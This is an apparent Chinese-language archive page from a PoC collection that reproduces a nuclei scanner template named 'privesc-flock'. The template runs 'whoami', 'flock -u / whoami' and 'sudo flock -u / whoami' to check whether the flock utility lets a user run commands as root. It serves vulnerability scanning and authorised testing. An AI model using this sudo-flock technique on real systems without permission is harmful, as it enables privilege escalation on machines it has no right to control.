---
title: 'privesc-flock: Flock - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Flock
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-flock.yaml
biupoc_url: https://poc.biu.life/ti/eyHUNvQBbGq1jBtOMWkRFgTeO9TB2KkvIMy2c6Gsb9mOj1UKupkWTeNhzG27qF8gW5fsRX_3aSH2ofcEx3ML
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-flock.yaml
- https://mygit.osfipin.com/release/139076779
- https://hacktricks.wiki/en/linux-hardening/privilege-escalation/wildcards-spare-tricks.html
- https://github.com/Sp4c3Tr4v3l3r/OSCP/blob/main/Linux%20Privilege%20Escalation.md
---

# privesc-flock: Flock - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eyHUNvQBbGq1jBtOMWkRFgTeO9TB2KkvIMy2c6Gsb9mOj1UKupkWTeNhzG27qF8gW5fsRX_3aSH2ofcEx3ML) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Flock
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

flock is a command-line utility in Unix-like operating systems that is used to manage file locks. It can be used to synchronize access to a file among multiple processes, preventing conflicts and ensuring data integrity. Additionally, flock can be used in shell scripts to control access to critical sections of code.

## PoC

```yaml
id: privesc-flock

info:
  name: Flock - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    flock is a command-line utility in Unix-like operating systems that is used to manage file locks. It can be used to synchronize access to a file among multiple processes, preventing conflicts and ensuring data integrity. Additionally, flock can be used in shell scripts to control access to critical sections of code.
  reference:
    - https://gtfobins.github.io/gtfobins/flock/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,flock,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      flock -u / whoami

  - engine:
      - sh
      - bash
    source: |
      sudo flock -u / whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a004730450220072bde0174a1fa2f7a052070195451b79aad0293aaa92ee3b143357e26b42e0f022100961ad3876b40112db2ec728c93f061b3a2f049579b56c117f9588426ddb1b5d9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-flock-flock-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-flock-flock-privilege-escalation.yaml)


## 参考链接

- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-flock.yaml
- https://mygit.osfipin.com/release/139076779
- https://hacktricks.wiki/en/linux-hardening/privilege-escalation/wildcards-spare-tricks.html
- https://github.com/Sp4c3Tr4v3l3r/OSCP/blob/main/Linux%20Privilege%20Escalation.md
